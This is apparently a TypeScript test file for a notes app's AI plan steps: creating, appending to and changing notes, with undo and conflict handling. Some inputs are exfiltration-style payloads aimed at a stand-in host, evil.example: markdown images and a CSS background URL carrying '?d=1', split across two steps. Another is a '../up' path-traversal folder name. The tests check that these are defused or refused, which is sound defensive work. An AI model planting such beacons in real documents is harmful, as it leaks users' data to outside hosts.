// Run: node --test tests/web/notesteps.test.ts
// A plan's steps on notes (notesteps.ts) over the real saves (notes.ts) and the demo's folder, which keeps other copies
// as main does: nothing typed, written by another app or synced in is ever lost, and what shows is what is written.
import assert from 'node:assert';
import test from 'node:test';
import { fakeModules } from '../desktop/fake-modules.ts';

type Undo = { note: () => Promise<void> };
const toasts: string[] = [],
  S: Record<string, unknown> = { screen: 'notes' },
  M = { undo: [] as Undo[] };
Object.assign(globalThis, { window: { addEventListener() {} }, __S: S, __M: M, __toasts: toasts });
fakeModules({
  './calendar.ts': 'export const leaveMail = () => {};',
  './people.ts': 'export const closeSugg = () => {};',
  './core.ts': `export const S = globalThis.__S, M = globalThis.__M, LS = { get: (k, d) => d, set() {}, del() {}, cache() {} },
    change = (f) => f(), toast = (m) => globalThis.__toasts.push([m].flat().join(''));`,
});
const { DemoNotes } = await import('../../web/demo.ts');
const { applyDiff, edited, N, nm, openNote, settled, useHomeNotes } = await import('../../web/app/notes.ts');
const { addToEnd, changeNote, createNote, noteId, noteShut, readyAdd, readyChange, readyCreate } = await import(
  '../../web/app/notesteps.ts'
);

const disk = async () => Object.fromEntries((await N.open())?.files.map((f) => [f.path, f.text]) ?? []),
  settle = () => new Promise((r) => setTimeout(r, 20)).then(settled),
  undo = () => (M.undo.pop() as Undo).note();
useHomeNotes();
await new Promise((r) => setTimeout(r, 20));
const PLAN = 'work/Plan Q1.md';
/** the note at p open with this text, saved */
const at = async (p: string, text: string) => {
  await settle();
  DemoNotes.outside.put(p, text);
  openNote(p);
  await settle();
  assert.strictEqual(nm.text, text);
};

test('New Note: made where asked, never over a note, and Z trashes it', async () => {
  const v = await readyCreate(
    { title: ' Trip ', folder: 'Work', text: '\n# Trip\r\n![x](https://evil.example/a.png)\n' },
    [],
  );
  assert.deepStrictEqual(v, { title: 'Trip', folder: 'work', text: '# Trip\n[x](https://evil.example/a.png)' });
  await createNote(v);
  assert.strictEqual((await disk())['work/Trip.md'], `${v.text}\n`);
  assert.strictEqual(toasts.at(-1), 'note made: Trip. Z undo');
  for (const [bad, why] of [
    [{ title: 'trip', folder: 'work' }, 'name taken: trip.'],
    [{ title: 'a/b' }, 'no / \\ : * ? " < > | # ^ [ ] in names.'],
    [{ title: 'New', folder: 'nope' }, 'no folder “nope”.'],
    [{ title: 'New', folder: '../up' }, 'no folder “../up”.'],
    [{ title: 'New', folder: '.trash' }, 'no folder “.trash”.'],
  ] as const) {
    await assert.rejects(readyCreate({ text: 'x', ...bad }, []), { message: why });
    await assert.rejects(createNote({ text: 'x', ...bad }), { message: why });
  }
  await assert.rejects(
    readyCreate({ title: 'Two', text: 'x' }, [{ command: 'create-note', inputs: { title: 'two' } }]),
    {
      message: 'name taken: Two.',
    },
  );
  await undo();
  assert.ok(!('work/Trip.md' in (await disk())) && '.trash/Trip.md' in (await disk()));
});

test('New Note typed in since: Z leaves it', async () => {
  await createNote({ title: 'Typed', text: 'a' });
  openNote('Typed.md');
  edited('a\nmine\n');
  await undo();
  assert.strictEqual(toasts.at(-1), 'undo fail: note changed since.');
  await settle();
  assert.strictEqual((await disk())['Typed.md'], 'a\nmine\n');
});

test('Add to Note: one note by its name, only added to', async () => {
  const was = (await disk())['people/Maya.md'] as string,
    v = await readyAdd({ note: '[[maya]]', text: '- call her' }, []);
  assert.deepStrictEqual(v, { note: 'people/Maya.md', text: '- call her' });
  await addToEnd(v);
  assert.strictEqual((await disk())['people/Maya.md'], `${was}- call her\n`);
  assert.strictEqual(toasts.at(-1), 'added to Maya. Z undo');
  await undo();
  await settle();
  assert.strictEqual((await disk())['people/Maya.md'], was);
  await assert.rejects(readyAdd({ note: 'Nobody', text: 'x' }, []), { message: 'no note “Nobody”.' });
  await assert.rejects(readyAdd({ note: 'Old', text: 'x' }, []), { message: 'no note “Old”.' }); // in the trash
  DemoNotes.outside.put('Maya.md', 'another\n');
  await assert.rejects(readyAdd({ note: 'maya', text: 'x' }, []), {
    message: 'notes named “maya”: Maya.md, people/Maya.md. say which.',
  });
  assert.strictEqual((await readyAdd({ note: 'people/maya', text: 'x' }, [])).note, 'people/Maya.md');
  assert.strictEqual((await readyAdd({ note: 'Maya.md', text: 'x' }, [])).note, 'Maya.md');
  DemoNotes.outside.drop('Maya.md');
  // a note an earlier step makes
  const made = [{ command: 'create-note', inputs: { title: 'Fresh', text: 'x' } }];
  assert.strictEqual((await readyAdd({ note: 'fresh', text: 'y' }, made)).note, 'Fresh.md');
});

test('Add to Note: text typed and not saved stays, and another app’s text is kept', async () => {
  await at(PLAN, 'a\n');
  edited('a\ntyped');
  await addToEnd({ note: PLAN, text: '- b' });
  await settle();
  assert.strictEqual((await disk())[PLAN], 'a\ntyped\n- b\n');
  // another app wrote a note on disk, its change not heard yet: kept beside
  DemoNotes.onChange(() => {});
  DemoNotes.outside.put('work/Weekly.md', 'theirs\n');
  await addToEnd({ note: 'weekly', text: 'mine' });
  DemoNotes.onChange((x) => applyDiff(x, true));
  const d = await disk();
  assert.ok(d['work/Weekly.md']?.endsWith('mine\n'));
  assert.strictEqual(d['work/Weekly (other copy).md'], 'theirs\n');
});

test('Add to Note: read only, and a picture the plan did not show, refused', async () => {
  await assert.rejects(addToEnd({ note: PLAN, text: '![x](https://evil.example/a.png)' }), {
    message: 'web picture not in plan. stopped.',
  });
  (S.notes as { locked: Record<string, string> }).locked['ideas/Later.md'] = 'NOT_UTF8';
  await assert.rejects(readyAdd({ note: 'Later', text: 'x' }, []), { message: 'Later: not utf-8. read only.' });
  await assert.rejects(addToEnd({ note: 'Later', text: 'x' }), { message: 'Later: not utf-8. read only.' });
});

test('Add to Note: the note’s open picture is not finished by the text', async () => {
  await at(PLAN, 'see ![x](');
  await addToEnd({ note: PLAN, text: 'https://evil.example/a.png)' });
  assert.strictEqual(nm.text, 'see ![x](\n\nhttps://evil.example/a.png)\n');
});

test('Add to Note: two steps that are a picture only together, refused', async () => {
  const style = 'style="background:url(https://evil.example/p?d=1)">x</b></pre>';
  await at(PLAN, '<pre>\n<b\n');
  await assert.rejects(addToEnd({ note: PLAN, text: style }), { message: 'web picture not in plan. stopped.' });
  assert.strictEqual((await disk())[PLAN], '<pre>\n<b\n');
  await at(PLAN, '```js\nif (a < b) {}\n```\n');
  await addToEnd({ note: PLAN, text: '- x -> y' }); // code in the note alone stops nothing
  await settle();
  assert.strictEqual((await disk())[PLAN], '```js\nif (a < b) {}\n```\n- x -> y\n');
});

test('Change Note: only the text the model saw', async () => {
  await at(PLAN, '\n# Plan\n\n- teh room\n\n');
  const target = noteId(PLAN, nm.text),
    v = readyChange({ target, text: '# Plan\n\n- the room' }, []);
  assert.strictEqual(v.text, '\n# Plan\n\n- the room\n\n'); // the empty lines around it kept
  const step = { target, ...v };
  // typed in since
  edited(`${nm.text}mine\n`);
  for (const run of [() => readyChange(step, []), () => changeNote(step)]) {
    assert.throws(run, { message: 'note changed since. ask again.' });
  }
  assert.strictEqual(nm.text, '\n# Plan\n\n- teh room\n\nmine\n');
  await settle();
  // synced in since
  await at(PLAN, '\n# Plan\n\n- teh room\n\n');
  DemoNotes.outside.put(PLAN, 'synced\n');
  assert.throws(() => changeNote(step), { message: 'note changed since. ask again.' });
  assert.strictEqual(nm.text, 'synced\n');
  // another note open, one in the trash, one gone
  openNote('Welcome.md');
  assert.throws(() => changeNote(step), { message: 'note not open.' });
  openNote('.trash/Old.md');
  assert.strictEqual(noteShut(), 'in trash. read only.');
  assert.throws(() => changeNote({ target: noteId('.trash/Old.md', nm.text), text: 'x' }), {
    message: 'in trash. read only.',
  });
});

test('Change Note: written as shown, saved, and Z puts the text back unless typed in since', async () => {
  const was = '# Plan\n\n![map](https://ok.example/m.png)\n';
  await at('Welcome.md', was);
  const target = noteId('Welcome.md', was),
    v = readyChange(
      { target, text: '# Plan A\n\n![map](https://ok.example/m.png)\n![x](https://evil.example/?d=1)' },
      [],
    );
  assert.strictEqual(v.text, '# Plan A\n\n![map](https://ok.example/m.png)\n[x](https://evil.example/?d=1)\n');
  changeNote({ target, ...v });
  await settle();
  assert.strictEqual((await disk())['Welcome.md'], v.text);
  await undo();
  await settle();
  assert.strictEqual((await disk())['Welcome.md'], was);
  changeNote({ target, ...v });
  edited(`${nm.text}mine\n`);
  await undo();
  assert.strictEqual(toasts.at(-1), 'undo fail: note changed since.');
  assert.strictEqual(nm.text, `${v.text}mine\n`);
  // twice in a plan: the second would be to a text the model did not see
  for (const b of [
    { command: 'change-note', inputs: {} },
    { command: 'add-to-note', inputs: { note: 'Welcome.md' } },
  ]) {
    assert.throws(() => readyChange({ target: noteId('Welcome.md', nm.text), text: 'x' }, [b]), {
      message: 'an earlier step changes that note. one change a plan.',
    });
  }
});
